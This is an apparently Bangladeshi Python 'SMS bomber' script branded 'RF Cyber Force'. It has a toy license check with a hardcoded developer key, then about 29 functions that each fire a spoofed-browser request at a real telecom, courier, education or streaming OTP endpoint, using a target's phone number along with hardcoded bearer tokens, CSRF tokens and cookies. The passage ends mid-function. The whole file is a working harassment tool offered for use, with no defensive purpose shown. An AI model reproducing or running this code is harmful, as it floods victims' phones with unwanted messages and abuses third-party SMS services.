import os
import sys
import time
import random
import string
import json
import urllib3
import base64
import logging
import platform
import importlib
import hashlib
import datetime
from datetime import datetime, timedelta
import requests
from requests.structures import CaseInsensitiveDict
from rich.progress import track

# Disable warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
requests.packages.urllib3.disable_warnings()

# Color codes
a = "\033[1;30m"
r = "\033[1;31m"
g = "\033[1;32m"
y = "\033[1;33m"
b = "\033[1;34m"
p = "\033[1;35m"
c = "\033[1;36m"
w = "\033[1;37m"
bgr = "\033[41m"
stp = "\033[1;0m"
itl = "\033[1;3m"
unl = "\033[1;4m"
lgt = "\033[1;1m"

# License configuration
LICENSE_FILE = "rf_license.dat"
DEV_KEY = "RF@DEV@2024"  # Developer Master Key

# User Agents
lmnXuserAgent1 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36"
lmnXuserAgent2 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
lmnXuserAgent3 = "Mozilla/5.0 (X11; Linux x66_64; rv:76.0) Gecko/20100101 Firefox/76.0"
lmnXuserAgent4 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0"
lmnXuserAgent5 = "Mozilla/5.0 (Linux; Android 8.0.0; SM-G960F Build/R16NW) AppleWebKit/537.36"
lmnXuserAgent6 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0)"
lmnXuserAgent7 = "Mozilla/5.0 (compatible; MSIE 8.0; Windows NT 6.0; Trident/4.0)"
lmnXuserAgent8 = "Mozilla/5.0 (Linux; Android 8.0.0; SM-G960F Build/R16NW) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/62.0.3202.84 Mobile Safari/537.36"
lmnXuserAgent9 = 'Mozilla/5.0 (Linux; Android 8.0.0; SM-G960F Build/R16NW) AppleWebKit/537.36'
lmnXuserAgent10 = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0)'
lmnXuserAgent11 = 'Mozilla/5.0 (iPhone; CPU iPhone OS 12_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0 Mobile/15E148 Safari/604.1'

# Access Versions
lmnXaccessVersion1 = '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"'
lmnXaccessVersion2 = '"Not A(Brand";v="8", "Chromium";v="132", "Google Chrome";v="132"'

RQS_ERR = "</> REQUESTS ERROR"

def Lxj(text):
    for x in text:
        sys.stdout.write(x)
        sys.stdout.flush()
        time.sleep(0.003)

def LijA(text):
    for x in text:
        sys.stdout.write(x)
        sys.stdout.flush()
        time.sleep(0.001)

def MH_HASIB(message):
    for i in track(range(40), description=f"{p}{message}"):
        time.sleep(0.01)

def SMS_SEND(message):
    print(f"{c} <{w}/{c}> {g}{message}")

# ========== LICENSE SYSTEM ==========

def generate_license(dev_mode=False):
    """Generate 30 days or 365 days license"""
    if dev_mode:
        expiry_date = (datetime.now() + timedelta(days=365)).strftime("%Y-%m-%d")
        license_type = "DEVELOPER"
    else:
        expiry_date = (datetime.now() + timedelta(days=30)).strftime("%Y-%m-%d")
        license_type = "USER"
    
    license_data = {
        "expiry": expiry_date,
        "created": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "type": license_type,
        "status": "active"
    }
    
    hash_string = f"RF-{expiry_date}-{license_type}-SECURE"
    license_data["hash"] = hashlib.md5(hash_string.encode()).hexdigest()
    
    with open(LICENSE_FILE, 'w') as f:
        json.dump(license_data, f, indent=4)
    
    return expiry_date, license_type

def check_license():
    """Check if license is valid"""
    
    # Developer mode check
    dev_input = input(f"{y}Press D for Developer Mode or Enter to continue: {stp}").strip().upper()
    if dev_input == "D":
        dev_key = input(f"{c}Enter Developer Key: {stp}").strip()
        if dev_key == DEV_KEY:
            print(f"{g}✓ Developer Mode Activated!{stp}")
            expiry, l_type = generate_license(dev_mode=True)
            print(f"{c}├─ License Type: {g}DEVELOPER{stp}")
            print(f"{c}├─ Valid until: {g}{expiry}{stp}")
            print(f"{c}└─ Status: {g}UNLIMITED ACCESS{stp}")
            time.sleep(2)
            return True
        else:
            print(f"{r}❌ Invalid Developer Key!{stp}")
            time.sleep(2)
    
    # Check if license file exists
    if not os.path.exists(LICENSE_FILE):
        print(f"\n{y}📝 First time setup - Generating 30 days license...{stp}")
        expiry, l_type = generate_license(dev_mode=False)
        print(f"{g}✅ License created!{stp}")
        print(f"{c}├─ License Type: {g}USER{stp}")
        print(f"{c}├─ Valid until: {g}{expiry}{stp}")
        print(f"{c}└─ Days: {g}30 days{stp}")
        print(f"\n{y}Press Enter to continue...{stp}")
        input()
        return True
    
    # Read and verify license
    try:
        with open(LICENSE_FILE, 'r') as f:
            license_data = json.load(f)
        
        expiry_date = datetime.strptime(license_data["expiry"], "%Y-%m-%d")
        today = datetime.now()
        license_type = license_data.get("type", "USER")
        
        # Verify hash
        hash_string = f"RF-{license_data['expiry']}-{license_type}-SECURE"
        expected_hash = hashlib.md5(hash_string.encode()).hexdigest()
        
        if license_data["hash"] != expected_hash:
            print(f"\n{r}❌ LICENSE TAMPERED!{stp}")
            print(f"{y}License file has been modified{stp}")
            time.sleep(3)
            return False
        
        # Check expiry
        if today > expiry_date:
            print(f"\n{r}❌ LICENSE EXPIRED!{stp}")
            print(f"{y}Expired on: {c}{license_data['expiry']}{stp}")
            time.sleep(3)
            return False
        
        # Show license info
        days_left = (expiry_date - today).days
        print(f"\n{g}✓ LICENSE ACTIVE{stp}")
        print(f"{c}├─ Type: {g}{license_type}{stp}")
        print(f"{c}├─ Valid until: {g}{license_data['expiry']}{stp}")
        print(f"{c}├─ Days left: {g}{days_left}{stp}")
        print(f"{c}└─ Status: {g}ACTIVE{stp}")
        
        if license_type == "DEVELOPER":
            print(f"{p}⚡ Developer Unlimited Access{stp}")
        
        print(f"\n{y}Press Enter to continue...{stp}")
        input()
        return True
        
    except Exception as e:
        print(f"\n{r}❌ LICENSE ERROR: {e}{stp}")
        time.sleep(3)
        return False

def renew_license():
    """License renewal option"""
    print(f"\n{y}══════ LICENSE RENEWAL ══════{stp}")
    print(f"{c}1. {w}Contact Developer")
    print(f"{c}2. {w}Enter Renewal Key")
    print(f"{c}3. {w}Exit")
    
    choice = input(f"\n{c}└─ Choose: {stp}")
    
    if choice == "1":
        print(f"\n{p}📞 RF Cyber Force{stp}")
        time.sleep(3)
        return False
    elif choice == "2":
        key = input(f"{y}Enter Renewal Key: {stp}")
        if key == "RF-RENEW-2024":
            os.remove(LICENSE_FILE)
            print(f"{g}✓ License Renewed!{stp}")
            generate_license(dev_mode=False)
            time.sleep(2)
            return True
        else:
            print(f"{r}❌ Invalid Key!{stp}")
            time.sleep(2)
            return False
    else:
        return False

# ========== API FUNCTIONS 1-60 ==========

# API 1
def lmnXlija_1(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'device_identifier': 'undefined',
            'device_name': 'undefined',
            'origin': 'https://go.paperfly.com.bd',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://go.paperfly.com.bd/',
            'sec-ch-ua': lmnXaccessVersion1,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent2,
        }
        json_data = {
            'full_name': 'Johny Singh',
            'company_name': 'lmnxlija',
            'email_address': 'lmnxlija9689@gmail.com',
            'phone_number': number,
        }
        response = requests.post('https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 2
def lmnXlija_2(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://ghoorilearning.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://ghoorilearning.com/',
            'sec-ch-ua': lmnXaccessVersion1,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent2,
        }
        params = {'_app_platform': 'web'}
        json_data = {'mobile_no': number}
        response = requests.post('https://api.ghoorilearning.com/api/auth/signup/otp', params=params, headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 3
def lmnXlija_3(number):
    try:
        headers = {
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://doctime.com.bd',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://doctime.com.bd/',
            'sec-ch-ua': lmnXaccessVersion1,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': lmnXuserAgent2,
        }
        json_data = {
            'data': {
                'country_calling_code': '88',
                'contact_no': number,
                'headers': {'PlatForm': 'Web'},
            },
        }
        response = requests.post('https://us-central1-doctime-465c7.cloudfunctions.net/sendAuthenticationOTPToPhoneNumber', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 4
def lmnXlija_4(number):
    try:
        headers = {
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'authorization': '',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://customer.sundarbancourierltd.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://customer.sundarbancourierltd.com/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent1,
        }
        json_data = {
            'operationName': 'CreateAccessToken',
            'variables': {'accessTokenFilter': {'userName': number}},
            'query': 'mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) {\n  createAccessToken(accessTokenFilter: $accessTokenFilter) {\n        message\n        statusCode\n        result {\n      phone\n      otpCounter\n      __typename\n        }\n        __typename\n  }\n}',
        }
        response = requests.post('https://api-gateway.sundarbancourierltd.com/graphql', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 5
def lmnXlija_5(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://apex4u.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://apex4u.com/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent1,
        }
        json_data = {'phoneNumber': number}
        response = requests.post('https://api.apex4u.com/api/auth/login', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 6
def lmnXlija_6(number):
    try:
        url = "https://webapi.robi.com.bd/v1/send-otp"
        headers = {
            "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTY5MjY0MjcyOCwibmJmIjoxNjkyNjQyNzI4LCJleHAiOjE2OTI2NDYzMjgsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.5xbPa1JiodXeIST6v9c0f_4thF6tTBzaLLfuHlN7NSc",
            "Content-Type": "application/json",
        }
        data = {"phone_number": number, "type": "doorstep"}
        response = requests.post(url, json=data, headers=headers, timeout=5)
    except:
        pass

# API 7
def lmnXlija_7(number):
    try:
        headers = {
            'Accept': '*/*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Cache-Control': 'no-cache',
            'Connection': 'keep-alive',
            'Origin': 'https://banglalink.net',
            'Pragma': 'no-cache',
            'Referer': 'https://banglalink.net/',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-site',
            'User-Agent': lmnXuserAgent1,
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
        }
        response = requests.get('https://web-api.banglalink.net/api/v1/user/number/validation/' + number, headers=headers, timeout=5)
    except:
        pass

# API 8
def lmnXlija_8(number):
    try:
        headers = {
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Cache-Control': 'no-cache',
            'Connection': 'keep-alive',
            'Content-Type': 'application/json',
            'Origin': 'https://banglalink.net',
            'Pragma': 'no-cache',
            'Referer': 'https://banglalink.net/',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-site',
            'User-Agent': lmnXuserAgent1,
            'client-security-token': '1737117495202678a4f37314e5=NDM4MDljM2MxNmQxMWNjNTcwM2JkODAwMjBhMjJkZjY5NDgxODkxMzk3N2MxYWRjZWRjMTc0YWQxODllMWUwZQ',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
        }
        json_data = {'mobile': number}
        response = requests.post('https://web-api.banglalink.net/api/v1/user/otp-login/request', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 9
def lmnXlija_9(number):
    try:
        headers = {
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Cache-Control': 'no-cache',
            'Connection': 'keep-alive',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': 'https://www.grameenphone.com',
            'Pragma': 'no-cache',
            'Referer': 'https://www.grameenphone.com/',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-site',
            'User-Agent': lmnXuserAgent1,
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
        }
        data = {'msisdn': number}
        response = requests.post('https://webloginda.grameenphone.com/backend/api/v1/otp', headers=headers, data=data, timeout=5)
    except:
        pass

# API 10
def lmnXlija_10(number):
    try:
        headers = {
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Authorization': 'Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTczNzExNzc2MSwibmJmIjoxNzM3MTE3NzYxLCJleHAiOjE3MzcxMjEzNjEsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.ZIMcWOnJi-7BcYkghuWGOuvK9oJZ9M-aS1G-wasT9OI',
            'Cache-Control': 'no-cache',
            'Connection': 'keep-alive',
            'Content-Type': 'application/json;charset=UTF-8',
            'Origin': 'https://www.robi.com.bd',
            'Pragma': 'no-cache',
            'Referer': 'https://www.robi.com.bd/',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-site',
            'User-Agent': lmnXuserAgent1,
            'X-CSRF-TOKEN': 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTczNzExNzc2MSwibmJmIjoxNzM3MTE3NzYxLCJleHAiOjE3MzcxMjEzNjEsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.ZIMcWOnJi-7BcYkghuWGOuvK9oJZ9M-aS1G-wasT9OI',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
        }
        json_data = {'phone_number': number, 'type': 'my_offer'}
        response = requests.post('https://webapi.robi.com.bd/v1/send-otp', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 11
def lmnXlija_11(number):
    try:
        url = "https://da-api.robi.com.bd/da-nll/otp/send"
        data = {"msisdn": number}
        headers = {"Content-Type": "application/json"}
        response = requests.post(url, json=data, headers=headers, timeout=5)
    except:
        pass

# API 12
def lmnXlija_12(number):
    try:
        headers = {
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Authorization': 'Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTczNzExNzc2MSwibmJmIjoxNzM3MTE3NzYxLCJleHAiOjE3MzcxMjEzNjEsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.ZIMcWOnJi-7BcYkghuWGOuvK9oJZ9M-aS1G-wasT9OI',
            'Cache-Control': 'no-cache',
            'Connection': 'keep-alive',
            'Content-Type': 'application/json;charset=UTF-8',
            'Origin': 'https://www.robi.com.bd',
            'Pragma': 'no-cache',
            'Referer': 'https://www.robi.com.bd/',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-site',
            'User-Agent': lmnXuserAgent1,
            'X-CSRF-TOKEN': 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTczNzExNzc2MSwibmJmIjoxNzM3MTE3NzYxLCJleHAiOjE3MzcxMjEzNjEsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.ZIMcWOnJi-7BcYkghuWGOuvK9oJZ9M-aS1G-wasT9OI',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
        }
        json_data = {'phone_number': number, 'name': 'Johny Singh', 'type': 'video-chat'}
        response = requests.post('https://webapi.robi.com.bd/v1/chat/send-otp', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 13
def lmnXlija_13(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://redx.com.bd',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://redx.com.bd/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent1,
        }
        json_data = {'phoneNumber': number}
        response = requests.post('https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 14
def lmnXlija_14(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json; charset=UTF-8',
            'origin': 'https://fundesh.com.bd',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://fundesh.com.bd/fundesh/profile',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': lmnXuserAgent1,
        }
        params = {'service_key': ''}
        json_data = {'msisdn': number}
        response = requests.post('https://fundesh.com.bd/api/auth/generateOTP', params=params, headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 15
def lmnXlija_15(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en',
            'application-name': 'web',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://bikroy.com/?login-modal=true&redirect-url=/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': lmnXuserAgent1,
        }
        params = {'phone': number}
        response = requests.get('https://bikroy.com/data/phone_number_login/verifications/phone_login', params=params, headers=headers, timeout=5)
    except:
        pass

# API 16
def lmnXlija_16(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://motionview.com.bd',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://motionview.com.bd/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent1,
        }
        json_data = {'phone': number}
        response = requests.post('https://api.motionview.com.bd/api/send-otp-phone-signup', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 17
def lmnXlija_17(number):
    try:
        headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'authorization': '',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://www.chorki.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://www.chorki.com/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent1,
        }
        params = {'country': 'BD', 'platform': 'web', 'language': 'en'}
        json_data = {'number': '+88' + number}
        response = requests.post('https://api-dynamic.chorki.com/v2/auth/login', params=params, headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 18
def lmnXlija_18(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://rental.jatri.co',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://rental.jatri.co/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': lmnXuserAgent1,
        }
        json_data = {'phone': '+88' + number, 'jatri_token': 'J9vuqzxHyaWa3VaT66NsvmQdmUmwwrHj'}
        response = requests.post('https://user-api.jslglobal.co:444/v2/send-otp', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 19
def lmnXlija_19(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://chinaonlinebd.com/login?next=/dashboard',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'token': '45601f3d391886fcec5f5a3f26780f21',
            'user-agent': lmnXuserAgent1,
        }
        params = {'phone': number}
        response = requests.get('https://chinaonlinebd.com/api/login/getOtp', params=params, headers=headers, timeout=5)
    except:
        pass

# API 20
def lmnXlija_20(number):
    try:
        headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'authorization': '',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://www.deeptoplay.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://www.deeptoplay.com/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent1,
        }
        params = {'country': 'BD', 'platform': 'web', 'language': 'en'}
        json_data = {'number': '+88' + number}
        response = requests.post('https://api.deeptoplay.com/v2/auth/login', params=params, headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 21
def lmnXlija_21(number):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/json',
            'origin': 'https://shikho.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://shikho.com/',
            'sec-ch-ua': lmnXaccessVersion2,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': lmnXuserAgent1,
        }
        json_data = {'phone': number, 'type': 'student', 'auth_type': 'signup', 'vendor': 'shikho'}
        response = requests.post('https://api.shikho.com/auth/v2/send/sms', headers=headers, json=json_data, timeout=5)
    except:
        pass

# API 22
def lmnXlija_22(number):
    try:
        url5 = "https://api.redx.com.bd/v1/user/signup"
        headers5 = CaseInsensitiveDict()
        headers5["Accept"] = "application/json, text/plain, */*"
        headers5["Accept-Encoding"] = "gzip, deflate, br"
        headers5["Accept-Language"] = "en-US,en;q=0.5"
        headers5["Connection"] = "keep-alive"
        headers5["Content-Type"] = "application/json"
        headers5["Cookie"] = "_ga=GA1.3.1117093475.951445077; _gid=GA1.3.134905361.951445077; WZRK_S_4R6-9R6-155Z=%7B%22p%22%3A1%2C%22s%22%3A951410497%2C%22t%22%3A951445096%7D; WZRK_G=6184e322525e444ab0f771f7f041933a; _fbp=fb.2.951445106167.1213159921; _hjSessionUser_2064965=eyJpZCI6ImRhMmMzMDY1LWNkMDYtNWFlOC04NTA4LTg0MzYzYWM4Y2RiNyIsImNyZWF0ZWQiOjE2NTE0NDUxMDkwMjMsImV4aXN0aW5nIjpmYWxzZX0=; _hjFirstSeen=1; _hjSession_2064965=eyJpZCI6IjMxMGI0MDQ2LTY3OGUtNDM2OS1hOWY1LTRlYzlmOWEyMDhkNCIsImNyZWF0ZWQiOjE2NTE0NDUxMTg1NzgsImluU2FtcGxlIjpmYWxzZX0=; _hjAbsoluteSessionInProgress=1"
        headers5["Host"] = "api.redx.com.bd"
        headers5["Origin"] = "https://redx.com.bd"
        headers5["Referer"] = "https://redx.com.bd/registration/"
        headers5["TE"] = "Trailers"
        headers5["User-Agent"] = lmnXuserAgent3
        headers5["x-access-token"] = "Bearer null"
        data5 = '{"name":"961096106","phoneNumber":"' + number + '","service":"redx"}'
        res = requests.post(url5, headers=headers5, data=data5, timeout=5)
    except:
        pass

# API 23
def lmnXlija_23(number):
    try:
        res = requests.get("https://bikroy.com/data/phone_number_login/verifications/phone_login?phone=" + number, timeout=5)
    except:
        pass

# API 24
def lmnXlija_24(number):
    try:
        response = requests.post('https://www.bioscopelive.com/en/login/send-otp?phone=88' + number + '&operator=bd-otp', timeout=5)
    except:
        pass

# API 25
def lmnXlija_25(number):
    try:
        response = requests.post('https://ss.binge.buzz/otp/send/login' + number, timeout=5)
    except:
        pass

# API 26
def lmnXlija_26(number):
    try:
        url3 = "https://fundesh.com.bd/api/auth/generateOTP?service_key="
        headers3 = CaseInsensitiveDict()
        headers3["Content-Type"] = "application/json"
        data3 = '{"msisdn":"' + number + '"}'
        res = requests.post(url3, headers=headers3, data=data3, timeout=5)
    except:
        pass

# API 27
def lmnXlija_27(number):
    try:
        url = "https://applink.com.bd/appstore-v4-server/login/otp/request"
        headers = {
            "User-Agent": lmnXuserAgent4,
            "Referer": "https://applink.com.bd/",
            "Content-Type": "application/json",
            "Origin": "https://applink.com.bd",
        }
        data = {"msisdn": "88" + number}
        response = requests.post(url, headers=headers, data=json.dumps(data), verify=False, timeout=5)
    except:
        pass

# API 28
def lmnXlija_28(number):
    try:
        url = "https://chokrojan.com/api/v1/passenger/login/mobile"
        headers = {
            "User-Agent": lmnXuserAgent4,
            "domain-name": "chokrojan.com",
            "user-platform": "3",
            "company-id": "1",
            "Origin": "https://chokrojan.com",
            "Referer": "https://chokrojan.com/login",
            "Cookie": "_ga_TXX7J24H07=GS1.1.1681140800.3.1.1681142406.0.0.0; _ga=GA1.1.162112941.1678173405; _fbp=fb.1.1678173407195.536316567",
            "Content-Type": "application/json",
        }
        data = json.dumps({"mobile_number": number})
        response = requests.post(url, headers=headers, data=data, verify=False, timeout=5)
    except:
        pass

# API 29
def lmnXlija_29(number):
    try:
        url = "https://chokrojan.com/api/v1/passenger/login/mobile"
        headers = {
            "User-Agent": lmnXuserAgent4,
            "domain-name": "chokrojan.com",
            "user-platform": "3",
            "company-id": "1",
            "Origin": "https://chokrojan.com",
            "Referer": "https://chokrojan.com/login",
            "Cookie": "_ga_TXX7J24H07=GS1.1.1681140800.3.1.1681142406.0.0.0; _ga=GA1.1.162112941.1678173405; _fbp=fb.1.1678173407195.536316567",
            "Content-Type": "application/json",
        }
        data = {"mobile_number": number}
